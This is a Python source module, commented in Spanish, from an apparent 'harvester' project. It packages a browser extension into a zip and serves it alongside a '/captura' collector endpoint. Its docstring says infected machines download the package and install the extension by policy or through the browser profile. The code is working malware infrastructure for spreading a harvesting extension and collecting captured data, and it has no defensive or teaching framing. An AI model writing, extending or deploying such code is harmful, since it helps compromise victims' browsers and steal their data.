"""Empaquetado de la extension y servidor que sirve el paquete y el collector.

La extension vive en ``extension/`` del repositorio. Se empaqueta en un zip
que cualquier equipo infectado puede bajar y usar para instalarla por politica
o a traves del perfil, y el mismo servidor que atiende ``/captura`` sirve el
paquete para que el navegador lo obtenga sin pedirlo a internet.
"""
from __future__ import annotations

import zipfile
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Callable

NOMBRE_PAQUETE = "sga-harvester-ext.zip"
RUTA_PAQUETE = "/ext.zip"


def origen_extension() -> Path:
    """Directorio de la extension dentro del repositorio (o la copia empaquetada)."""
    from harvester import installer

    raiz = installer.workspace_source()
    if raiz is not None:
        candidato = Path(raiz) / "extension"
        if candidato.is_dir():
            return candidato
    empaquetado = installer.packaged_copy() / "extension"
    if empaquetado.is_dir():
        return empaquetado
    return Path(__file__).resolve().parent.parent / "extension"


def empaquetar(destino: Path | None = None) -> dict[str, object]:
    """Genera el zip de la extension; devuelve el archivo y su tamano."""
    fuente = origen_extension()
    destino = destino or (fuente.parent / NOMBRE_PAQUETE)
    if not fuente.is_dir():
        return {"ok": False, "error": f"sin directorio de extension en {fuente}"}
    with zipfile.ZipFile(destino, "w", zipfile.ZIP_DEFLATED) as archivo:
        for parte in sorted(fuente.rglob("*")):
            if parte.is_file():
                archivo.write(parte, parte.relative_to(fuente).as_posix())
    return {"ok": True, "archivo": str(destino), "tamano": destino.stat().st_size,
            "origen": str(fuente)}


def servir(puerto: int, guardar: Callable[[dict[str, str]], dict[str, object]] | None = None,
           paquete: Path | None = None) -> ThreadingHTTPServer:
    """Sirve ``/captura`` (collector) y ``/ext.zip`` (paquete de la extension)."""
    from harvester import collector

    paquete_ruta = paquete or (origen_extension().parent / NOMBRE_PAQUETE)

    class _Mix(collector._Handler):
        def do_GET(self) -> None:
            if self.path != RUTA_PAQUETE or not paquete_ruta.exists():
                self.send_response(404)
                self.end_headers()
                return
            cuerpo = paquete_ruta.read_bytes()
            self.send_response(200)
            self.send_header("Content-Type", "application/zip")
            self.send_header("Content-Length", str(len(cuerpo)))
            self.end_headers()
            self.wfile.write(cuerpo)

    servidor = ThreadingHTTPServer(("127.0.0.1", puerto), _Mix)
    return servidor